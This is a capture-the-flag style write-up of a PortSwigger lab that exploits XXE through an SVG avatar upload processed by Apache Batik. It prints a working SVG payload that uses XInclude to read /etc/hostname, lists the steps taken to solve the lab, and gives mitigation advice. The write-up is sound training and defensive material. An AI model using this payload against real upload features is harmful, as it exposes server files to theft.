# PortSwigger Lab: Exploiting XXE via image file upload

## Lab Description

* **Platform:** PortSwigger Web Security Academy
* **Difficulty:** Practitioner
* **Objective:** Upload an SVG image that, when processed by the Apache Batik library, displays the contents of the `/etc/hostname` file. Submit the hostname value to solve the lab.

## Vulnerability Analysis

The application allows users to attach avatar images to comments and processes them using the Apache Batik library. SVG is an XML-based image format, and Batik parses it as XML. While Batik blocks traditional DTD-based XXE (external entities via `DOCTYPE`), it still processes `XInclude` directives by default. This allows an attacker to embed an `XInclude` reference to a local file inside an SVG, which Batik resolves during rendering and displays as text on the resulting image.

## Exploitation Steps

1. Opened the lab and navigated to a blog post page with a comment form that accepts avatar uploads.
2. Created a malicious SVG file ([`avatar.svg`](avatar.svg)) using `XInclude` to read `/etc/hostname`:
   ```xml
   <?xml version="1.0" standalone="yes"?>
   <svg width="500" height="200" xmlns="http://www.w3.org/2000/svg" xmlns:xinclude="http://www.w3.org/2001/XInclude">
     <rect width="500" height="200" fill="white"/>
     <text font-size="24" x="10" y="40" fill="black">
       <xinclude:include href="file:///etc/hostname" parse="text"/>
     </text>
   </svg>
   ```
3. Uploaded the SVG file as an avatar in the comment form and submitted the comment.
4. Viewed the posted comment on the blog page — the avatar displayed the contents of `/etc/hostname` (`c7b1ef9718fb`) as plain text instead of an image.
5. Copied the hostname value and submitted it via the "Submit solution" button.

## Evidence

### SVG Payload with XInclude Injection
![SVG payload with XInclude injection](screenshots/12-xxe-svg-payload.png)

### Avatar Displaying /etc/hostname Contents After Batik Processing
![Avatar displaying /etc/hostname contents after Batik processing](screenshots/13-xxe-avatar-hostname-poc.png)

### Lab Solved Confirmation
![Lab solved confirmation](screenshots/14-xxe-lab-solved.png)

## Mitigation

To prevent XXE via image upload, the XML parser used for SVG processing must disable both external entity resolution and `XInclude` processing. For Apache Batik this means configuring the XML parser factory to disable `XInclude` and external entities before parsing. General recommendations:

* Disable `XInclude` support in the parser (e.g., set feature `http://apache.org/xml/features/xinclude` to `false`).
* Disable external entity and DTD processing (`resolve_entities=False`, `no_network=True`, `load_dtd=False`).
* Validate uploaded files by MIME type and content, not just by file extension.
* Convert uploaded SVGs to raster formats (PNG/JPEG) on a sandboxed service before storing or displaying them.
* Apply a strict Content-Security-Policy and sandbox uploaded images to prevent script execution.

> **Note:** `XInclude` is a separate inclusion mechanism from DTD entities, so disabling only DTD processing (as in earlier labs) does not protect against this vector. Both must be disabled for complete XXE mitigation.
